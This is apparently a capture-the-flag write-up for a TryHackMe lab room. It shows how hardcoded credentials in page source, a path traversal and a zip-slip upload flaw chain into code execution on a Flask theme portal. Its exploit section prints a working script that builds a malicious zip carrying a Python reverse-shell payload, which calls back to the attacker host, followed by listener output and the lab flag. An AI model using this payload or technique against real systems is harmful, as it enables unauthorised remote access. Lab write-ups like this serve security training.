# **The Hollow Shell**

Room: https://tryhackme.com/room/hh-thehollowshell-ddb582ac

Author: `xG//05t`  
Date: Friday, August 07, 2026

> **Note:** This document is written for educational purposes and covers a TryHackMe lab machine provisioned for the Hacker Holidays 2026 event. All activity described here took place against an authorised, isolated target.

> **Note:** Credentials, keys, and flags are recorded unmasked throughout. Rotate anything reused outside the lab.

> **Note:** The target address throughout is `10.67.133.192`. Restarting the room reprovisions the box and issues a new address, and shell IDs are `uuid4().hex[:12]` so they differ on every upload, so substitute both when reproducing. The attacker address `192.168.135.141` is the `tun0` address of the Kali box used here; read yours back with `ip -4 addr show tun0` before building any payload.

---

# **Summary**

`The Hollow Shell` continues the Byte Lotus Hacker Holidays 2026 storyline. The target exposes SSH on 22 and a Gunicorn-fronted Flask application on 5000 called `Byte Lotus // Room Service`, a staff portal for pushing ambiance themes to in-room tablets.

The application takes a `.zip` upload it calls a "shell", extracts it, and serves the extracted assets back out. Three defects stack into remote code execution:

1. Staff credentials sit in an HTML comment on `/login`.
2. The asset-serving route joins an unsanitised `shell_id` into the base path, so a `..` segment reparents it and discloses the application source.
3. The extractor writes zip member names directly, giving arbitrary write anywhere the service account can reach.

The source disclosure is what reveals the target: a background process, `theme_worker.py`, polls a `hooks/` directory every twenty seconds and pipes any `.py` file it finds straight into the Python interpreter. Zip slip drops a file there. This walkthrough covers the direct exploitation path rather than that discovery work, since once the hook directory is known the traversal read is no longer needed. The flag is `THM{z1p_sl1pp3d_1nt0_a_sh3ll}`.

The room briefing is a literal description of the bug. "Slip something inside" is zip slip. "Hold it to your ear" is reading the extracted contents back out.

---

# **Attack Chain**

```
rustscan / nmap
  -> 22 (OpenSSH 9.6p1) + 5000 (Gunicorn, Flask "Byte Lotus Room Service")
  -> view page source on /login, staff creds in an HTML comment
       concierge : StayNoticed2024!
  -> sign in, view source on /dashboard
       upload = POST /upload, field "shell", .zip with a shell.json manifest
       page names a "theme worker" that applies "automation hooks"
       uploads land in shells/<id>/, served with no session required
  -> source disclosure via the shell_id segment names the target
       theme_worker.py polls hooks/*.py every 20s
       pipes file contents into `sys.executable -`
  -> zip slip via unsanitised zf.namelist() (arbitrary write)
       zip member "../../hooks/evil.py" lands in BASE_DIR/hooks/
       relative traversal, so the absolute path never needs to be known
  -> worker executes the hook within 20s
       reverse shell to Kali tun0 :443, caught with penelope
       = interactive PTY as roomservice (uid 996) in /var/www/conch
  -> FLAG: /home/roomservice/flag.txt
       THM{z1p_sl1pp3d_1nt0_a_sh3ll}
```

---

# **1. Reconnaissance**

`rustscan` piped into `nmap` for service detection and default scripts.

```bash
rustscan -a 10.67.133.192 --ulimit 5000 -- -n -Pn -sV -sC -oN Thehollowshell.nmap
```

Two ports open.

```
22/tcp   open  ssh   OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http  Gunicorn
| http-title: Byte Lotus \xE2\x80\x94 Room Service
|_Requested resource was /login
|_http-server-header: gunicorn
```

Port 5000 behind Gunicorn means a Python WSGI application, so Flask or Django. Everything redirects to `/login`.

---

# **2. Credentials in Page Source**

`/login` renders a plain sign-in form with nothing useful on the page itself. View the page source. An HTML comment sits above the form.

```html
<!--
  ───────────────────────────────────────────────────────────────
   Byte Lotus // internal display-manager portal
   New on the floor team? IT seeds every property with the same
   starter login until you set your own:
       user: concierge
       pass: StayNoticed2024!
   (rotate it from Settings on first sign-in — most people forget)
  ───────────────────────────────────────────────────────────────
-->
```

Credentials are `concierge` : `StayNoticed2024!`. Sign in through the browser. This is the third Byte Lotus room to seed demo credentials in page source, after the `dj`/`dj` comment on Beach Bar and the template creator account on Infinity Pool.

---

# **3. Mapping the Application**

View the source of `/dashboard`. The page states the entire mechanic in plain language, so no fuzzing or route discovery is needed.

```html
<div class="panel">
  <h2>Bring a shell ashore</h2>
  <p class="lede">
    Found something on the beach? Upload it as a <b>shell</b>
    (a <code style="font-family:var(--mono)">.zip</code> souvenir pack) to set the ambiance on the
    in-room tablets. Each shell must contain a <b>shell.json</b> manifest
    listing its assets (images, stylesheets).
  </p>

  <form method="post" action="/upload" enctype="multipart/form-data">
    <label for="shell">Shell (.zip)</label>
    <input type="file" id="shell" name="shell" accept=".zip">
    <button type="submit">Hold it to the room's ear</button>
  </form>

  <div class="note">
    A shell may include optional <b>automation hooks</b> — the theme worker
    applies these for you shortly after the shell comes ashore, so you don't
    have to touch each tablet by hand. Allowed asset types:
    <code>png jpg gif svg css json</code>.
  </div>
</div>
```

Four things worth pulling out of that:

- The upload is a `POST` to `/upload`, form field `shell`, `.zip` only.
- Every archive must carry a `shell.json` manifest naming its assets.
- Allowed asset types are `png jpg gif svg css json`, an extension allowlist that turns out to apply only to the *declared* assets and not to what is actually written to disk.
- A "theme worker" applies "automation hooks" shortly after upload. A second process touching uploaded content on a timer is the interesting part, and nothing on the page says what form a hook takes.

The second panel lists what is currently published and, usefully, exposes the storage path:

```html
<div class="panel">
  <h2>Shells on display</h2>
  <p class="lede">Currently playing across the property's rooms.</p>
    <ul class="themes">
        <li>
          <span class="name">Beach Shell Souvenir</span>
          <span class="id">shells/64268bcd12d9/</span>
        </li>
    </ul>
</div>
```

Each upload lands in `shells/<id>/` where `<id>` is a fresh twelve character hex string. That path is served back over HTTP, and unlike `/dashboard` and `/upload` it needs no session, so extracted content is readable by anyone.

---

# **4. Remote Code Execution**

The dashboard advertises "automation hooks" but never says what one is. The application source answers that, and it is readable because the asset route joins the `shell_id` segment into its base path without sanitising it, so a `..` there reparents the directory being served. Alongside the app sits `theme_worker.py`, a companion process that scans a `hooks/` directory every twenty seconds, reads each `.py` file, deletes it, and pipes the contents into a fresh Python interpreter. Anything written into that directory runs. That is the target, and reaching it is the only thing the rest of this section does.

The extraction directory is `BASE_DIR/shells/<id>/`, so a zip member named `../../hooks/evil.py` resolves to `BASE_DIR/hooks/evil.py`.

> **Note:** The absolute path turns out to be `/var/www/conch/hooks`, but that is not knowable from outside the box. Nothing the application returns discloses where it lives on disk, and it is not the `/var/www/html` that most Apache-fronted rooms use. It also does not matter. The zip member is a *relative* traversal from wherever extraction happens, so the payload lands correctly without the absolute path ever being known. `/var/www/conch` is confirmed only after the shell returns, from the prompt.

Build a legitimate souvenir pack first and upload it. This confirms the manifest is accepted and that extracted assets really are served back, before any payload is involved.

```
shell/
├── images/
│   └── xghost.png
├── index.html
└── shell.json
```

`index.html` is cosmetic filler so the pack looks like a real ambiance bundle; the application never reads it. The PNG only needs a valid magic number, not a valid image.

```bash
mkdir -p shell/images && cd shell
printf '\x89PNG\r\n\x1a\n' > images/xghost.png
```

`shell.json`:

```json
{
  "name": "Beach Shell Souvenir",
  "version": "1.0.0",
  "assets": [
    "images/xghost.png"
  ],
  "entry": "index.html"
}
```

```bash
zip -r ../shell.zip .
```

Upload it through the dashboard. The confirmation names the directory it landed in, which is what the next command needs:

```
Shell 'Beach Shell Souvenir' brought ashore. Stored at shells/64268bcd12d9/ and held to the room's ear.
```

```bash
curl http://10.67.133.192:5000/shells/64268bcd12d9/images/xghost.png
```

The PNG magic bytes return. The upload and serve path works end to end.

Now the same structure with a traversal member added. `exploit.py`, written and run from inside `shell/` so that `../evil.zip` lands beside `shell.zip`:

```python
import zipfile, json

payload = ('import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.135.141",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")')

with zipfile.ZipFile("../evil.zip", "w") as z:
    z.writestr("shell.json", json.dumps({"name":"Evil Shell Souvenir","version":"1.0.0","assets":["images/xghost.png"],"entry":"index.html"}))
    z.writestr("images/xghost.png", b"\x89PNG\r\n\x1a\n")
    z.writestr("../../hooks/evil.py", payload)
```

```bash
python3 exploit.py
```

The manifest carries a real `name` and a real `assets` list so the upload passes validation and reads as an ordinary souvenir pack in the shells listing. The decoy PNG ships as a genuine member so the declared asset actually exists on disk.

Start the listener:

```bash
penelope -i tun0 -p 443
```

Upload `evil.zip` through the dashboard.

```
Shell 'Evil Shell Souvenir' brought ashore. Stored at shells/c06d95e90a60/ and held to the room's ear.
```

Within the twenty second poll interval the worker picks up `hooks/evil.py`, deletes it, and pipes it into the interpreter.

```
[+] [New Reverse Shell] => tryhackme-2404 10.67.133.192 Linux-x86_64 roomservice(996) Session ID <1>
[+] Attempting to deploy Python Agent...
[+] PTY upgrade successful via /usr/bin/python3
[+] Interacting with session [1] - PTY - Menu key F12
roomservice@tryhackme-2404:/var/www/conch$
```

Interactive shell as `roomservice`, uid 996, working directory `/var/www/conch`, host `tryhackme-2404`.

> **Note:** A blocking payload is safe here. The worker launches each hook with `Popen` and writes to stdin without ever calling `wait()`, so it never reaps the child. `pty.spawn` holds that child open indefinitely and the poll loop keeps cycling on schedule, so the shell survives and later hooks still fire. Had the worker used `subprocess.run` instead, the first reverse shell would have frozen the loop and no second hook would ever have run.

---

# **5. Flag**

```
roomservice@tryhackme-2404:/var/www/conch$ ls /home
roomservice  ubuntu
roomservice@tryhackme-2404:/var/www/conch$ cd /home/roomservice/
roomservice@tryhackme-2404:~$ ls -lah
total 28K
drwxr-x--- 2 roomservice roomservice 4.0K Jun 22 11:25 .
drwxr-xr-x 4 root        root        4.0K Jun 22 10:40 ..
-rw------- 1 roomservice roomservice  164 Jun 22 11:33 .bash_history
-rw-r--r-- 1 roomservice roomservice  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 roomservice roomservice 3.7K Feb 25  2020 .bashrc
-rw-r--r-- 1 roomservice roomservice  807 Feb 25  2020 .profile
-rw-r--r-- 1 root        root          30 Jun 22 12:00 flag.txt
roomservice@tryhackme-2404:~$ cat flag.txt
THM{z1p_sl1pp3d_1nt0_a_sh3ll}
```

`flag.txt` is owned by root at mode `0644`, so the `roomservice` context reads it with no further escalation. The room asks for a single flag and the chain ends here.

---

# **6. Cleanup**

Two shells were uploaded, `Beach Shell Souvenir` and `Evil Shell Souvenir`, each leaving an extracted directory under `shells/`. The hook itself needs no cleanup: the worker deletes each `.py` file as it reads it, before execution.

From the shell, remove the uploaded directories and confirm nothing is left pending:

```bash
rm -rf /var/www/conch/shells/64268bcd12d9 /var/www/conch/shells/c06d95e90a60
ls -la /var/www/conch/shells /var/www/conch/hooks
```

Then tear down the listener on the Kali box.

---

# **Artifacts Collected**

| Item | Value |
|---|---|
| Staff credentials | `concierge` : `StayNoticed2024!` |
| Application root | `/var/www/conch` |
| Service account | `roomservice` (uid 996, gid 996) |
| Hostname | `tryhackme-2404` |
| Hook poll interval | 20 seconds (`THEME_WORKER_POLL`) |
| Flag | `THM{z1p_sl1pp3d_1nt0_a_sh3ll}` |
